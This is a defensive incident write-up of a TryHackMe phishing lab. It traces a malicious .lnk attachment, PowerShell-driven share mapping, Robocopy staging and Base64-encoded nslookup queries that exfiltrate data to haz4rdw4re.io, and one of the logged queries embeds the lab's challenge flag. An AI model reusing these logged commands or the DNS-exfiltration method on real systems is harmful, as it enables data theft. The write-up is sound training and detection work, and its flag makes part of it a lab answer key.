# Phishing Attack Investigation

### Scenario 


This investigation was performed as part of the TryHackMe scenario **"Phishing Unfolding"**

The objective of the scenario was to monitor alerts in real time, investigate the activity occurring on the affected endpoint, identify the attack chain, and document the malicious activity.

The investigation was primarily performed using Splunk  available in the simulated environment.

---
	
### Executive Summary

The investigation started with a phishing email sent to Michael Ascot, identified as the CEO of the company. The email contained a ZIP archive named `ImportantInvoice-February.zip`.

The investigation identified a sequence of suspicious activities on the affected host. These included the creation of a PowerShell script, mapping of a network drive containing financial records, copying of files from the mapped drive using `Robocopy.exe`, creation of an archive containing the staged data, and multiple `nslookup.exe` executions against `haz4rdw4re.io`.

Several of the DNS queries contained Base64-encoded data. After decoding, some fragments were identified as parts of filenames that had previously been copied from the network drive. This provides evidence consistent with an attempted DNS-based data exfiltration.

---

## 3. Initial Access – Phishing Email

### Alert 1005 – Suspicious Attachment Found in Email

**Alert type:** Phishing
**Severity:** Low
**Classification:** True Positive
**Affected user:** `michael.ascot`
**Affected host:** `win-3450`

**Sender:** `john@hatmakereurope.xyz`
**Recipient:** `michael.ascot@tryhatme.com`
**Attachment:** `ImportantInvoice-February.zip`
**Timestamp:** `08/25/2026 14:10:58.712`

Michael Ascot is identified as the CEO of the company, making him a high-value target for a phishing attack.

The attachment was investigated using its SHA-256 hash:

`145BB70ABD0CC625F4A7ADD8CFB08982C39C4573470C8B87DB41D755BD2F9EA0`

VirusTotal did not return detections for this hash.

The archive contained a file with a double extension. A double extension can be used to disguise an executable or otherwise suspicious file as a legitimate document.

Splunk/Sysmon also showed the ZIP archive being created in Outlook's local cache:

```text
Event.code: 11
Process: OUTLOOK.exe
Host: win-3450
PID: 8668
Path:
C:\Users\michael.ascot\AppData\Local\Microsoft\Windows\
INetCache\Content.Outlook\UP4KOJQB\ImportantInvoice-February.zip

Timestamp: 08/25/2026 14:31:05.712
```

### Assessment

The email is considered as the initial access vector. The combination of a suspicious sender, a high-value target, a ZIP attachment and a suspicious file inside the archive is consistent with spearphishing attachment activity.

---

## 4. PowerShell Activity

### Execution following the phishing attachment

Splunk/Sysmon showed a suspicious `.lnk` file inside the extracted phishing archive:

```text
Event.code: 15
Process: Explorer.EXE
PID: 3180
Path:
C:\Users\michael.ascot\AppData\Local\Temp\5\
Temp1_ImportantInvoice-Febrary.zip\ImportantInvoice-Febrary\invioce.pdf.lnk
```

### Alert 1020 – PowerShell Script in Downloads Folder

**Alert type:** Process
**Severity:** Low
**Classification:** True Positive
**Affected user:** `michael.ascot`
**Affected host:** `win-3450`

```text
Event.code: 11
Process: powershell.exe
PID: 9060
Path:
C:\Users\michael.ascot\Downloads\PowerView\.ps1

Timestamp: 08/25/2026 14:32:28.712
```

A PowerShell script was created in the user's Downloads directory shortly after the phishing attachment was observed.

Further investigation identified another PowerShell process:

```text
Process: powershell.exe
PID: 3728
Path:
C:\Users\michael.ascot\AppData\Local\Temp\5\
__PSScriptPolicyTest_b1baaotg.vsb.ps1

Timestamp: 08/25/2026 14:32:42.712
```

The same PowerShell process subsequently created an `exfiltration` directory:

```text
Process: powershell.exe
PID: 3728
Path:
C:\Users\michael.ascot\Downloads\exfiltration

Timestamp: 08/25/2026 14:34:16.712
```

### Assessment

The creation of the PowerShell script followed by the creation of a directory named `exfiltration` is suspicious, particularly because additional data collection activity followed.

The available events do not independently prove that the PowerShell script was launched directly from the phishing attachment. Therefore, this relationship is treated as an assessment based on the timeline rather than a confirmed fact.

---

## 5. Network Drive Access

### Alert 1022 – Network drive mapped to a local drive

**Alert type:** Execution
**Severity:** Medium
**Classification:** True Positive

```text
Event.code: 1
Process: net.exe
PID: 5784
Parent PID: 3728
Parent: powershell.exe

Command line:
"C:\Windows\system32\net.exe" use Z: \\FILESRV-01\SSF-FinancialRecords

Working directory:
C:\Users\michael.ascot\Downloads\

Timestamp:
08/25/2026 14:34:23.712
```

The PowerShell process mapped the network share `SSF-FinancialRecords` to drive `Z:`.

The name of the share indicates that it may contain financial or other sensitive business information.

### Assessment

The mapping of the network share is significant because it is immediately followed by file-copy activity from the `Z:` drive into the previously created `exfiltration` directory.

---

## 6. Data Collection and Staging

### Alert 1023 – Suspicious Parent-Child Relationship

**Process:** `Robocopy.exe`
**Parent:** `powershell.exe`
**PID:** `8356`
**Parent PID:** `3728`

```text
"C:\Windows\system32\Robocopy.exe" .
C:\Users\michael.ascot\Downloads\exfiltration /E

Working directory:
Z:\

Timestamp:
08/25/2026 14:35:10.712
```

`Robocopy.exe` is a legitimate Windows utility used to copy files. However, in this context it was launched by PowerShell with `Z:\` as the working directory and copied data into the `exfiltration` directory.

Splunk showed files being created in the destination directory:

```text
ClientPortfolioSummary.xlsx
InvestorPresentation2023.pptx
```

These files originated from the mapped network drive.

### Assessment

The use of a legitimate Windows utility does not by itself indicate malicious activity. However, the process context is suspicious because:

1. PowerShell mapped the financial-records share.
2. `Robocopy.exe` was launched by the same PowerShell process.
3. The source was the mapped `Z:` drive.
4. The destination was a directory named `exfiltration`.
5. Business documents were subsequently created in that directory.

This activity is consistent with data collection and staging prior to exfiltration.

---

## 7. Network Drive Removal and Archive Creation

### Alert 1024 – Network Drive Disconnected

**Process:** `net.exe`
**PID:** `8004`
**Parent PID:** `3728`
**Parent:** `powershell.exe`

```text
"C:\Windows\system32\net.exe" use Z: /delete

Timestamp:
08/25/2026 14:35:21.712
```

Shortly afterwards, the following file was created:

```text
C:\Users\michael.ascot\Downloads\exfiltration\exfilt8me.zip

Timestamp:
08/25/2026 14:35:39.712
```

### Assessment

The network share was disconnected after the files had been copied. The creation of `exfilt8me.zip` in the same staging directory suggests that the collected files were subsequently archived.

This sequence is consistent with preparation of collected data for exfiltration.

---

## 8. Suspected DNS-Based Exfiltration

### Alerts 1025–1034 – Suspicious `nslookup.exe` Activity

Multiple instances of `nslookup.exe` were launched by the same PowerShell process:

```text
Parent process: powershell.exe
Parent PID: 3728
Working directory:
C:\Users\michael.ascot\Downloads\exfiltration\
```

The queries were directed to:

```text
haz4rdw4re.io
```

Examples include:

```text
UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io
8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv.haz4rdw4re.io
U3VtbWFyeS54bHN4c87JTM0rCcgvKk.haz4rdw4re.io
nLz8nMDy7NzU0sqtSryCmu4OVyprsk.haz4rdw4re.io
AFBLAwQUAAAACAC9oC5XHhlO5R8AAA.haz4rdw4re.io
AdAAAAHQAAAEludmVzdG9yUHJlc2Vu.haz4rdw4re.io
dGF0aW9uMjAyMy5wcHR488wrSy0uyS.haz4rdw4re.io
8KKEotTs0rSSzJzM8zMjAy1isoKKkA.haz4rdw4re.io
VEhNezE0OTczMjFmNGY2ZjA1OWE1Mm.haz4rdw4re.io
RmYjEyNGZiMTY1NjZlfQ==.haz4rdw4re.io
```

The repeated use of `nslookup.exe`, the common external domain, and encoded-looking subdomains are suspicious.

Some values were decoded using CyberChef.

For example:

```text
U3VtbWFyeS54bHN4...
```

was identified as containing:

```text
Summary.xlsx
```

Another encoded value produced a fragment corresponding to:

```text
...tation2023.pptx
```

This is consistent with the previously observed file:

```text
InvestorPresentation2023.pptx
```

### Assessment

The decoded values are significant because they correspond to filenames that were previously copied into the staging directory.

The repeated `nslookup.exe` requests therefore appear to be more than ordinary DNS resolution activity. The pattern is consistent with an attempt to transfer encoded information through DNS queries.

The available logs do not provide enough evidence to confirm exactly how much data was successfully transferred or whether the attacker-controlled server successfully received it. Therefore, this activity should be described as **suspected DNS-based exfiltration**, rather than confirmed successful exfiltration.

---

## 9. Attack Timeline

| Time      | Event                                   | Significance                       |
| --------- | --------------------------------------- | ---------------------------------- |
| 14:10:58  | Phishing email received                 | Initial access                     |
| 14:31:05  | ZIP attachment created in Outlook cache | Attachment activity                |
| 14:32:28  | PowerShell script created               | Suspicious execution               |
| 14:34:16  | `exfiltration` directory created        | Data staging                       |
| 14:34:23  | `Z:` mapped to financial records share  | Access to potential sensitive data |
| 14:35:10  | `Robocopy.exe` copies files from `Z:`   | Data collection                    |
| 14:35:21  | `Z:` disconnected                       | End of network-share access        |
| 14:35:39  | `exfilt8me.zip` created                 | Data archiving                     |
| 14:36:08+ | Multiple `nslookup.exe` processes       | Suspected DNS exfiltration         |

---

## 10. Attack Chain

The observed activity can be summarized as:

```text
Phishing Email
|
Suspicious ZIP Attachment
|
invoice.pdf.lnk
|
PowerShell Activity
|
Exfiltration Directory Created
|
Network Share Mapped (Z:)
|
Robocopy Copies Business Documents
|
Network Share Disconnected
|
Collected Data Archived
|
Multiple nslookup Requests
|
Encoded Data in DNS Queries
|
Suspected DNS-Based Exfiltration
```

---

## 11. MITRE ATT&CK Mapping

Technique:  Phishing: Spearphishing Attachment                              
ID: T1566.001 
Observed Activity: Malicious ZIP attachment delivered through email                               

Technique: Command and Scripting Interpreter: PowerShell 
ID: T1059.001 
Observed Activity: PowerShell processes used during the attack 

Technique: Network Share Discovery / Access              
ID: T1135  
Observed Activity: Access to `\\FILESRV-01\SSF-FinancialRecords`   

Technique: Data Staged                                  
ID: T1074.001 
Observed Activity: Files placed in `Downloads\exfiltration`         

Technique: Archive Collected Data   
ID: T1560.001 
Observed Activity: `exfilt8me.zip` created                          

Technique: Automated Collection                         
ID: T1119   
Observed Activity: Multiple files copied using `Robocopy.exe`       

Technique: Application Layer Protocol: DNS               
ID: T1071.004 |
Observed Activity: `nslookup.exe` used with encoded subdomains      

> **Note:** ATT&CK mappings are based on the observed behavior and should be treated as analyst mapping rather than proof that every technique was definitively performed.

---

## 12. Indicators of Compromise

### Host

```text
win-3450
```

### User

```text
michael.ascot
```

### Email

```text
Sender: john@hatmakereurope.xyz
Recipient: michael.ascot@tryhatme.com
Attachment: ImportantInvoice-February.zip
```

### File Hash

```text
SHA-256:
145BB70ABD0CC625F4A7ADD8CFB08982C39C4573470C8B87DB41D755BD2F9EA0
```

### Files

```text
invoice.pdf.lnk
PowerView\.ps1
ClientPortfolioSummary.xlsx
InvestorPresentation2023.pptx
exfilt8me.zip
```

### Domain

```text
haz4rdw4re.io
```

### Suspicious Processes

```text
powershell.exe
net.exe
Robocopy.exe
nslookup.exe
```

---

## 13. Conclusion

The investigation identified a complete sequence of suspicious activity beginning with a phishing email containing a ZIP attachment and progressing to PowerShell execution, access to a network share containing financial records, collection and staging of business documents, archiving of the collected data, and multiple DNS queries containing encoded data.

The strongest evidence of malicious activity is the combination of the PowerShell process, the mapping of `SSF-FinancialRecords`, the subsequent use of `Robocopy.exe` to copy documents into an `exfiltration` directory, and the later `nslookup.exe` activity containing encoded fragments that correspond to previously collected filenames.

The activity is consistent with an attempted data theft operation involving **DNS-based exfiltration**.

Successful exfiltration cannot be conclusively confirmed from the available Splunk events alone.

## 14. Analyst Notes and Limitations

This investigation was performed in a simulated TryHackMe environment using Splunk.
The attack chain is based on observed events, process relationships, and their timestamps. 
The DNS activity is consistent with attempted DNS-based exfiltration, but the available logs do not confirm that the data was successfully transferred.
